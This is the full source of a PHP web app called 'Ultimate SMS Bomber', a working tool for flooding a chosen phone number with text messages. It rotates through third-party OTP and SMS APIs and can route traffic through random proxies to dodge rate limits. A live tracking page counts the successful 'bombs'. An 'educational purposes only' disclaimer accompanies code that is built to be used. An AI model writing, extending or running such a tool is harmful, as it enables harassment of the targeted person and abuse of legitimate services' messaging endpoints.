<?php
session_start();

require_once 'config.php';

function validatePhoneNumber($number) {
    $number = trim(str_replace([' ', '+91'], '', $number));
    if (is_numeric($number) && strlen($number) == 10) {
        return $number;
    }
    return false;
}

function getTarget() {
    if (isset($_POST['target']) && is_numeric($_POST['target'])) {
        $target = (int)$_POST['target'];
        if ($target >= 1 && $target <= MAX_SMS_COUNT) {
            return $target;
        }
    }
    return false;
}

function loadProxies() {
    $proxyFile = 'proxies.txt';
    if (!file_exists($proxyFile)) {
        return [];
    }
    
    $proxies = file($proxyFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    return array_values(array_filter(array_map('trim', $proxies)));
}

function getRandomProxy($proxies) {
    if (empty($proxies)) {
        return null;
    }
    
    return $proxies[array_rand($proxies)];
}

function parseProxy($proxyString) {
    $parts = explode(':', $proxyString);
    
    if (count($parts) >= 2) {
        $proxy = [
            'ip' => $parts[0],
            'port' => $parts[1]
        ];
        
        if (count($parts) >= 4) {
            $proxy['username'] = $parts[2];
            $proxy['password'] = $parts[3];
        }
        
        return $proxy;
    }
    
    return null;
}

function sendBomb($phone, $api, $proxy = null) {
    try {
        $url = $api['url'];
        $method = $api['method'];
        
        $payload = json_encode($api['payload']);
        $payload = str_replace('{{target}}', $phone, $payload);
        $payload = json_decode($payload, true);
        
        $headers = [];
        if (isset($api['headers'])) {
            foreach ($api['headers'] as $key => $value) {
                $headers[] = "$key: $value";
            }
        }
        
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, API_TIMEOUT);
        curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
        
        if ($proxy) {
            curl_setopt($ch, CURLOPT_PROXY, $proxy['ip']);
            curl_setopt($ch, CURLOPT_PROXYPORT, $proxy['port']);
            
            if (isset($proxy['username']) && isset($proxy['password'])) {
                curl_setopt($ch, CURLOPT_PROXYUSERPWD, $proxy['username'] . ':' . $proxy['password']);
            }
        }
        
        if ($method === 'POST') {
            curl_setopt($ch, CURLOPT_POST, true);
            
            $specialAPIs = ['aakash', 'TrulyMadly', 'NoBroker'];
            if (in_array($api['name'], $specialAPIs)) {
                curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($payload));
            } else {
                curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($payload));
                $headers[] = 'Content-Type: application/json';
            }
        }
        
        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        
        if (ENABLE_LOGGING) {
            $proxyInfo = $proxy ? " via proxy {$proxy['ip']}:{$proxy['port']}" : " without proxy";
            logMessage("API: {$api['name']} | Phone: $phone | HTTP Code: $httpCode" . $proxyInfo);
        }
        
        return in_array($httpCode, [200, 201]);
    } catch (Exception $e) {
        if (ENABLE_LOGGING) {
            logMessage("Error sending bomb: " . $e->getMessage());
        }
        return false;
    }
}

function runSingleBomb($phone, $apiIndex, $proxies = [], $delay = 0.5) {
    if (!file_exists(API_DATA_FILE)) {
        return ['error' => API_DATA_FILE . ' file not found.'];
    }
    
    $apis = json_decode(file_get_contents(API_DATA_FILE), true);
    if (!is_array($apis) || count($apis) == 0) {
        return ['error' => API_DATA_FILE . ' must be a non-empty list of APIs.'];
    }
    
    $api = $apis[$apiIndex % count($apis)];
    
    $proxy = null;
    if (!empty($proxies)) {
        $proxyString = getRandomProxy($proxies);
        if ($proxyString) {
            $proxy = parseProxy($proxyString);
        }
    }
    
    $ok = sendBomb($phone, $api, $proxy);
    
    usleep($delay * 1000000);
    
    return [
        'success' => true,
        'api' => $api['name'],
        'status' => $ok ? 'success' : 'failed',
        'timestamp' => date('H:i:s'),
        'proxy' => $proxy ? $proxy['ip'] . ':' . $proxy['port'] : 'none'
    ];
}

if (isset($_POST['action']) && $_POST['action'] === 'send_bomb') {
    $phone = validatePhoneNumber($_POST['phone'] ?? '');
    $apiIndex = intval($_POST['api_index'] ?? 0);
    $useProxies = isset($_POST['use_proxies']) && $_POST['use_proxies'] === 'true';
    $delay = floatval($_POST['delay'] ?? 0.5);
    
    $proxies = [];
    if ($useProxies) {
        $proxies = loadProxies();
    }
    
    if (!$phone) {
        echo json_encode(['error' => 'Invalid phone number']);
        exit;
    }
    
    $result = runSingleBomb($phone, $apiIndex, $proxies, $delay);
    echo json_encode($result);
    exit;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST' && !isset($_POST['action'])) {
    $phone = validatePhoneNumber($_POST['phone'] ?? '');
    $target = getTarget();
    $delay = floatval($_POST['delay'] ?? 0.5);
    $useProxies = isset($_POST['use_proxies']) && $_POST['use_proxies'] === 'on';
    
    if ($delay < MIN_DELAY || $delay > MAX_DELAY) {
        $error = "Delay must be between " . MIN_DELAY . " and " . MAX_DELAY . " seconds.";
    } elseif (!$phone) {
        $error = "Invalid phone number. Please enter a valid 10-digit number.";
    } elseif (!$target) {
        $error = "Invalid target count. Please enter a number between 1 and " . MAX_SMS_COUNT . ".";
    } else {
        $_SESSION['bombing_phone'] = $phone;
        $_SESSION['bombing_target'] = $target;
        $_SESSION['bombing_delay'] = $delay;
        $_SESSION['bombing_use_proxies'] = $useProxies;
        $_SESSION['bombing_started'] = true;
    }
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?php echo APP_NAME; ?> - Ultimate SMS Bomber</title>
    <style>
        :root {
            --primary: <?php echo THEME_COLOR_PRIMARY; ?>;
            --primary-dark: #cc0000;
            --secondary: <?php echo THEME_COLOR_SECONDARY; ?>;
            --dark-bg: <?php echo THEME_COLOR_BACKGROUND; ?>;
            --darker-bg: #000000;
            --card-bg: rgba(20, 20, 20, 0.8);
            --text: #ffffff;
            --text-secondary: #cccccc;
            --success: #00ff00;
            --failure: #ff0000;
        }

        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: var(--darker-bg);
            color: var(--text);
            min-height: 100vh;
            overflow-x: hidden;
            position: relative;
        }

        body::before {
            content: '';
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: 
                radial-gradient(circle at 10% 20%, rgba(255, 0, 0, 0.1) 0%, transparent 20%),
                radial-gradient(circle at 90% 80%, rgba(255, 0, 0, 0.1) 0%, transparent 20%),
                linear-gradient(135deg, var(--darker-bg) 0%, #1a0000 100%);
            z-index: -2;
        }

        .particles {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            z-index: -1;
            pointer-events: none;
        }

        .particle {
            position: absolute;
            background: var(--primary);
            border-radius: 50%;
            opacity: 0.3;
            animation: float 15s infinite linear;
        }

        @keyframes float {
            0% {
                transform: translateY(0) rotate(0deg);
                opacity: 0;
            }
            10% {
                opacity: 0.3;
            }
            90% {
                opacity: 0.4;
            }
            100% {
                transform: translateY(-100vh) rotate(360deg);
                opacity: 0;
            }
        }

        .container {
            max-width: 900px;
            margin: 2rem auto;
            padding: 2rem;
            background: rgba(20, 20, 20, 0.7);
            backdrop-filter: blur(12px);
            -webkit-backdrop-filter: blur(12px);
            border: 1px solid rgba(255, 0, 0, 0.2);
            border-radius: 20px;
            box-shadow: 0 8px 32px rgba(255, 0, 0, 0.2);
            position: relative;
            overflow: hidden;
        }

        .container::before {
            content: '';
            position: absolute;
            top: -2px;
            left: -2px;
            right: -2px;
            bottom: -2px;
            background: linear-gradient(45deg, var(--primary), #ff5555, var(--primary));
            z-index: -1;
            border-radius: 22px;
            animation: border-glow 3s ease-in-out infinite alternate;
        }

        @keyframes border-glow {
            0% {
                opacity: 0.3;
            }
            100% {
                opacity: 0.7;
            }
        }

        .header {
            text-align: center;
            margin-bottom: 2rem;
            position: relative;
        }

        .title {
            font-size: 3rem;
            font-weight: 800;
            background: linear-gradient(45deg, var(--primary), #ff5555);
            -webkit-background-clip: text;
            background-clip: text;
            color: transparent;
            text-shadow: 0 0 20px rgba(255, 0, 0, 0.3);
            margin-bottom: 0.5rem;
            letter-spacing: 2px;
        }

        .subtitle {
            color: var(--text-secondary);
            font-size: 1.2rem;
            margin-bottom: 1rem;
        }

        .version {
            color: var(--secondary);
            font-size: 0.9rem;
            background: rgba(0, 255, 0, 0.1);
            padding: 0.3rem 0.8rem;
            border-radius: 20px;
            display: inline-block;
        }

        .form-group {
            margin-bottom: 1.5rem;
        }

        .form-group label {
            display: block;
            margin-bottom: 0.5rem;
            color: var(--text-secondary);
            font-weight: 500;
        }

        .input-field {
            width: 100%;
            padding: 1rem;
            background: rgba(30, 30, 30, 0.7);
            border: 1px solid rgba(255, 0, 0, 0.3);
            border-radius: 12px;
            color: var(--text);
            font-size: 1rem;
            transition: all 0.3s ease;
            backdrop-filter: blur(5px);
        }

        .input-field:focus {
            outline: none;
            border-color: var(--primary);
            box-shadow: 0 0 0 3px rgba(255, 0, 0, 0.2);
        }

        .checkbox-group {
            display: flex;
            align-items: center;
            margin-bottom: 1.5rem;
        }

        .checkbox-group input {
            margin-right: 0.5rem;
            width: 1.2rem;
            height: 1.2rem;
        }

        .checkbox-group label {
            margin-bottom: 0;
            color: var(--text-secondary);
        }

        .btn {
            width: 100%;
            padding: 1.2rem;
            background: linear-gradient(45deg, var(--primary), var(--primary-dark));
            color: white;
            border: none;
            border-radius: 12px;
            font-size: 1.1rem;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s ease;
            text-transform: uppercase;
            letter-spacing: 1px;
            position: relative;
            overflow: hidden;
        }

        .btn:hover {
            transform: translateY(-2px);
            box-shadow: 0 10px 25px rgba(255, 0, 0, 0.4);
        }

        .btn:active {
            transform: translateY(0);
        }

        .btn::before {
            content: '';
            position: absolute;
            top: 0;
            left: -100%;
            width: 100%;
            height: 100%;
            background: linear-gradient(90deg, transparent, rgba(255, 255, 255, 0.2), transparent);
            transition: 0.5s;
        }

        .btn:hover::before {
            left: 100%;
        }

        .tracking-container {
            background: rgba(30, 30, 30, 0.7);
            border: 1px solid rgba(0, 255, 0, 0.2);
            border-radius: 15px;
            padding: 1.5rem;
            margin: 1.5rem 0;
            backdrop-filter: blur(5px);
            display: none;
        }

        .tracking-title {
            color: var(--secondary);
            text-align: center;
            margin-bottom: 1rem;
            font-size: 1.5rem;
        }

        .stats-grid {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 1rem;
            margin-bottom: 1.5rem;
        }

        .stat-card {
            background: rgba(40, 40, 40, 0.7);
            border-radius: 12px;
            padding: 1rem;
            text-align: center;
            border: 1px solid rgba(255, 255, 255, 0.1);
        }

        .stat-value {
            font-size: 2rem;
            font-weight: 700;
            margin: 0.5rem 0;
        }

        .stat-success {
            color: var(--success);
        }

        .stat-failure {
            color: var(--failure);
        }

        .stat-attempts {
            color: #00aaff;
        }

        .stat-label {
            font-size: 0.9rem;
            color: var(--text-secondary);
        }

        .progress-container {
            margin: 1.5rem 0;
        }

        .progress-label {
            display: flex;
            justify-content: space-between;
            margin-bottom: 0.5rem;
            color: var(--text-secondary);
        }

        .progress-bar {
            height: 20px;
            background: rgba(40, 40, 40, 0.7);
            border-radius: 10px;
            overflow: hidden;
            border: 1px solid rgba(255, 0, 0, 0.2);
        }

        .progress-fill {
            height: 100%;
            background: linear-gradient(90deg, var(--primary), #ff5555);
            border-radius: 10px;
            width: 0%;
            transition: width 0.5s ease;
        }

        .details-container {
            background: rgba(30, 30, 30, 0.7);
            border-radius: 15px;
            padding: 1.5rem;
            margin: 1.5rem 0;
            backdrop-filter: blur(5px);
            border: 1px solid rgba(255, 255, 255, 0.1);
            display: none;
        }

        .details-title {
            color: var(--text);
            text-align: center;
            margin-bottom: 1rem;
            font-size: 1.3rem;
        }

        .results-table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 1rem;
        }

        .results-table th {
            background: rgba(255, 0, 0, 0.2);
            padding: 0.8rem;
            text-align: left;
            border-bottom: 2px solid var(--primary);
        }

        .results-table td {
            padding: 0.8rem;
            border-bottom: 1px solid rgba(255, 255, 255, 0.1);
        }

        .results-table tr:last-child td {
            border-bottom: none;
        }

        .results-table tr:hover {
            background: rgba(255, 255, 255, 0.05);
        }

        .status-success {
            color: var(--success);
            font-weight: bold;
        }

        .status-failed {
            color: var(--failure);
            font-weight: bold;
        }

        .result-container {
            background: rgba(30, 30, 30, 0.7);
            border-radius: 15px;
            padding: 1.5rem;
            margin-top: 1.5rem;
            text-align: center;
            border: 1px solid rgba(255, 0, 0, 0.2);
            backdrop-filter: blur(5px);
            display: none;
        }

        .result-title {
            font-size: 1.8rem;
            margin-bottom: 1rem;
            color: var(--secondary);
        }

        .result-message {
            font-size: 1.2rem;
            margin: 1rem 0;
            padding: 1rem;
            border-radius: 10px;
        }

        .result-success {
            background: rgba(0, 255, 0, 0.1);
            color: var(--success);
            border: 1px solid rgba(0, 255, 0, 0.3);
        }

        .result-failure {
            background: rgba(255, 0, 0, 0.1);
            color: var(--failure);
            border: 1px solid rgba(255, 0, 0, 0.3);
        }

        .error {
            background: rgba(255, 0, 0, 0.1);
            color: var(--failure);
            padding: 1rem;
            border-radius: 10px;
            margin: 1rem 0;
            border: 1px solid rgba(255, 0, 0, 0.3);
            text-align: center;
        }

        .footer {
            text-align: center;
            margin-top: 2rem;
            color: var(--text-secondary);
            font-size: 0.9rem;
        }

        .disclaimer {
            background: rgba(255, 0, 0, 0.1);
            border: 1px solid rgba(255, 0, 0, 0.2);
            border-radius: 10px;
            padding: 1rem;
            margin: 1.5rem 0;
            text-align: center;
        }

        @media (max-width: 768px) {
            .container {
                margin: 1rem;
                padding: 1.5rem;
            }
            
            .title {
                font-size: 2.2rem;
            }
            
            .stats-grid {
                grid-template-columns: 1fr;
            }
            
            .results-table {
                font-size: 0.8rem;
            }
        }

        @keyframes pulse {
            0% { transform: scale(1); }
            50% { transform: scale(1.05); }
            100% { transform: scale(1); }
        }

        .pulse {
            animation: pulse 0.5s ease;
        }

        .live-indicator {
            display: inline-block;
            width: 10px;
            height: 10px;
            background-color: var(--success);
            border-radius: 50%;
            margin-right: 5px;
            animation: blink 1s infinite;
        }

        @keyframes blink {
            0% { opacity: 1; }
            50% { opacity: 0.5; }
            100% { opacity: 1; }
        }
        
        .spinner {
            border: 4px solid rgba(255, 255, 255, 0.3);
            border-radius: 50%;
            border-top: 4px solid var(--primary);
            width: 30px;
            height: 30px;
            animation: spin 1s linear infinite;
            margin: 0 auto;
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        
        .spinner-container {
            text-align: center;
            padding: 1rem;
        }
    </style>
</head>
<body>
    <div class="particles" id="particles"></div>
    
    <div class="container">
        <div class="header">
            <h1 class="title"><?php echo strtoupper(APP_NAME); ?></h1>
            <p class="subtitle">Ultimate SMS Bombing Tool</p>
            <span class="version">Version <?php echo APP_VERSION; ?> by <?php echo APP_AUTHOR; ?></span>
        </div>
        
        <?php if ($_SERVER['REQUEST_METHOD'] !== 'POST' || isset($error)): ?>
            <?php if (isset($error)): ?>
                <div class="error"><?php echo htmlspecialchars($error); ?></div>
            <?php endif; ?>
            
            <div class="disclaimer">
                <strong>⚠️ DISCLAIMER:</strong> This tool is for educational purposes only. Unauthorized use is illegal and unethical.
            </div>
            
            <form method="POST" id="bomberForm">
                <div class="form-group">
                    <label for="phone">Target Phone Number</label>
                    <input type="text" id="phone" name="phone" class="input-field" placeholder="Enter 10-digit phone number (without +91)" required>
                </div>
                
                <div class="form-group">
                    <label for="target">Number of SMS to Send (1-<?php echo MAX_SMS_COUNT; ?>)</label>
                    <input type="number" id="target" name="target" class="input-field" min="1" max="<?php echo MAX_SMS_COUNT; ?>" value="10" required>
                </div>
                
                <div class="form-group">
                    <label for="delay">Delay Between Messages (<?php echo MIN_DELAY; ?>-<?php echo MAX_DELAY; ?> seconds)</label>
                    <input type="number" id="delay" name="delay" class="input-field" step="0.1" min="<?php echo MIN_DELAY; ?>" max="<?php echo MAX_DELAY; ?>" value="0.5" required>
                </div>
                
                <div class="checkbox-group">
                    <input type="checkbox" id="use_proxies" name="use_proxies">
                    <label for="use_proxies">Use Proxies (requires proxies.txt file)</label>
                </div>
                
                <button type="submit" class="btn" id="startBtn">💣 START BRUTAL BOMBING</button>
            </form>
        <?php elseif (isset($_SESSION['bombing_started']) && $_SESSION['bombing_started']): ?>
            <div class="tracking-container" id="trackingContainer" style="display: block;">
                <h2 class="tracking-title"> LIVE TRACKING </h2>
                
                <div class="stats-grid">
                    <div class="stat-card">
                        <div class="stat-value stat-success" id="successCount">0</div>
                        <div class="stat-label">SUCCESS</div>
                    </div>
                    
                    <div class="stat-card">
                        <div class="stat-value stat-failure" id="failureCount">0</div>
                        <div class="stat-label">FAILED</div>
                    </div>
                    
                    <div class="stat-card">
                        <div class="stat-value stat-attempts" id="attemptCount">0</div>
                        <div class="stat-label">ATTEMPTS</div>
                    </div>
                </div>
                
                <div class="progress-container">
                    <div class="progress-label">
                        <span>Progress</span>
                        <span id="progressText">0/<?php echo $_SESSION['bombing_target']; ?></span>
                    </div>
                    <div class="progress-bar">
                        <div class="progress-fill" id="progressFill"></div>
                    </div>
                </div>
            </div>
            
            <div class="details-container" id="detailsContainer" style="display: block;">
                <h3 class="details-title"> 
                    <span class="live-indicator"></span>
                    LIVE MESSAGE STATUS
                </h3>
                <div style="max-height: 300px; overflow-y: auto;">
                    <table class="results-table" id="liveResults">
                        <thead>
                            <tr>
                                <th>#</th>
                                <th>API Service</th>
                                <th>Status</th>
                                <th>Proxy</th>
                                <th>Time</th>
                            </tr>
                        </thead>
                        <tbody id="resultsBody">
                        </tbody>
                    </table>
                </div>
            </div>
            
            <div class="result-container" id="finalResults">
                <h2 class="result-title">BOMBING COMPLETE</h2>
                
                <div class="result-message" id="resultMessage">
                </div>
                
                <div class="stats-grid">
                    <div class="stat-card">
                        <div class="stat-value stat-success" id="finalSuccessCount">0</div>
                        <div class="stat-label">SUCCESS</div>
                    </div>
                    
                    <div class="stat-card">
                        <div class="stat-value stat-failure" id="finalFailureCount">0</div>
                        <div class="stat-label">FAILED</div>
                    </div>
                    
                    <div class="stat-card">
                        <div class="stat-value stat-attempts" id="finalAttemptCount">0</div>
                        <div class="stat-label">ATTEMPTS</div>
                    </div>
                </div>
                
                <a href="brutal_bomber_ajax.php"><button class="btn">NEW BOMBING SESSION</button></a>
            </div>
            
            <div class="spinner-container" id="spinnerContainer">
                <div class="spinner"></div>
                <p>Initializing bombing sequence...</p>
            </div>
            
            <script>
                function createParticles() {
                    const particlesContainer = document.getElementById('particles');
                    const particleCount = 50;
                    
                    for (let i = 0; i < particleCount; i++) {
                        const particle = document.createElement('div');
                        particle.classList.add('particle');
                        
                        const size = Math.random() * 10 + 2;
                        particle.style.width = `${size}px`;
                        particle.style.height = `${size}px`;
                        
                        particle.style.left = `${Math.random() * 100}%`;
                        particle.style.top = `${Math.random() * 100}%`;
                        
                        const duration = Math.random() * 20 + 10;
                        particle.style.animationDuration = `${duration}s`;
                        
                        const delay = Math.random() * 5;
                        particle.style.animationDelay = `${delay}s`;
                        
                        particlesContainer.appendChild(particle);
                    }
                }
                
                document.addEventListener('DOMContentLoaded', function() {
                    createParticles();
                    
                    const phone = "<?php echo $_SESSION['bombing_phone']; ?>";
                    const target = <?php echo $_SESSION['bombing_target']; ?>;
                    const delay = <?php echo $_SESSION['bombing_delay']; ?>;
                    const useProxies = <?php echo isset($_SESSION['bombing_use_proxies']) && $_SESSION['bombing_use_proxies'] ? 'true' : 'false'; ?>;
                    
                    const successCount = document.getElementById('successCount');
                    const failureCount = document.getElementById('failureCount');
                    const attemptCount = document.getElementById('attemptCount');
                    const progressText = document.getElementById('progressText');
                    const progressFill = document.getElementById('progressFill');
                    const resultsBody = document.getElementById('resultsBody');
                    const finalResults = document.getElementById('finalResults');
                    const spinnerContainer = document.getElementById('spinnerContainer');
                    const resultMessage = document.getElementById('resultMessage');
                    const finalSuccessCount = document.getElementById('finalSuccessCount');
                    const finalFailureCount = document.getElementById('finalFailureCount');
                    const finalAttemptCount = document.getElementById('finalAttemptCount');
                    
                    let successes = 0;
                    let failures = 0;
                    let attempts = 0;
                    let apiIndex = 0;
                    
                    function sendBomb() {
                        if (successes >= target || attempts >= (target * 4)) {
                            showFinalResults();
                            return;
                        }
                        
                        const xhr = new XMLHttpRequest();
                        const formData = new FormData();
                        formData.append('action', 'send_bomb');
                        formData.append('phone', phone);
                        formData.append('api_index', apiIndex);
                        formData.append('use_proxies', useProxies ? 'true' : 'false');
                        formData.append('delay', delay);
                        
                        xhr.open('POST', 'brutal_bomber_ajax.php', true);
                        xhr.onreadystatechange = function() {
                            if (xhr.readyState === 4) {
                                if (xhr.status === 200) {
                                    try {
                                        const response = JSON.parse(xhr.responseText);
                                        if (response.error) {
                                            console.error('Error:', response.error);
                                            attempts++;
                                            updateUI(null, 'failed');
                                        } else {
                                            attempts++;
                                            if (response.status === 'success') {
                                                successes++;
                                            } else {
                                                failures++;
                                            }
                                            
                                            updateUI(response, response.status);
                                        }
                                        
                                        apiIndex++;
                                        
                                        setTimeout(sendBomb, 100);
                                    } catch (e) {
                                        console.error('Error parsing response:', e);
                                        attempts++;
                                        updateUI(null, 'failed');
                                        apiIndex++;
                                        setTimeout(sendBomb, 100);
                                    }
                                } else {
                                    console.error('HTTP Error:', xhr.status);
                                    attempts++;
                                    updateUI(null, 'failed');
                                    apiIndex++;
                                    setTimeout(sendBomb, 100);
                                }
                            }
                        };
                        
                        xhr.send(formData);
                    }
                    
                    function updateUI(result, status) {
                        successCount.textContent = successes;
                        successCount.classList.add('pulse');
                        setTimeout(() => successCount.classList.remove('pulse'), 500);
                        
                        failureCount.textContent = failures;
                        failureCount.classList.add('pulse');
                        setTimeout(() => failureCount.classList.remove('pulse'), 500);
                        
                        attemptCount.textContent = attempts;
                        attemptCount.classList.add('pulse');
                        setTimeout(() => attemptCount.classList.remove('pulse'), 500);
                        
                        progressText.textContent = `${successes}/${target}`;
                        const percentage = Math.min(100, (successes / target) * 100);
                        progressFill.style.width = `${percentage}%`;
                        
                        if (result) {
                            const row = document.createElement('tr');
                            row.innerHTML = `
                                <td>${attempts}</td>
                                <td>${result.api}</td>
                                <td class="${result.status === 'success' ? 'status-success' : 'status-failed'}">
                                    ${result.status === 'success' ? '✅ SUCCESS' : '❌ FAILED'}
                                </td>
                                <td>${result.proxy || 'none'}</td>
                                <td>${result.timestamp}</td>
                            `;
                            
                            if (resultsBody.firstChild) {
                                resultsBody.insertBefore(row, resultsBody.firstChild);
                            } else {
                                resultsBody.appendChild(row);
                            }
                            
                            resultsBody.parentElement.scrollTop = 0;
                        }
                        
                        if (successes >= target || attempts >= (target * 4)) {
                            setTimeout(showFinalResults, 500);
                        }
                    }
                    
                    function showFinalResults() {
                        document.getElementById('trackingContainer').style.display = 'none';
                        document.getElementById('detailsContainer').style.display = 'none';
                        spinnerContainer.style.display = 'none';
                        
                        finalResults.style.display = 'block';
                        
                        finalSuccessCount.textContent = successes;
                        finalFailureCount.textContent = failures;
                        finalAttemptCount.textContent = attempts;
                        
                        if (successes >= target) {
                            resultMessage.innerHTML = '🎯 TARGET REACHED SUCCESSFULLY!';
                            resultMessage.className = 'result-message result-success';
                        } else {
                            resultMessage.innerHTML = '⚠️ TARGET NOT REACHED';
                            resultMessage.className = 'result-message result-failure';
                        }
                        
                        <?php unset($_SESSION['bombing_started']); ?>
                    }
                    
                    sendBomb();
                });
            </script>
        <?php else: ?>
            <div class="error">Invalid request. Please go back and try again.</div>
            <a href="brutal_bomber_ajax.php"><button class="btn">GO BACK</button></a>
        <?php endif; ?>
        
        <div class="footer">
            <p>⚠️ This tool is for educational purposes only. Unauthorized use is illegal.</p>
        </div>
    </div>
</body>
</html>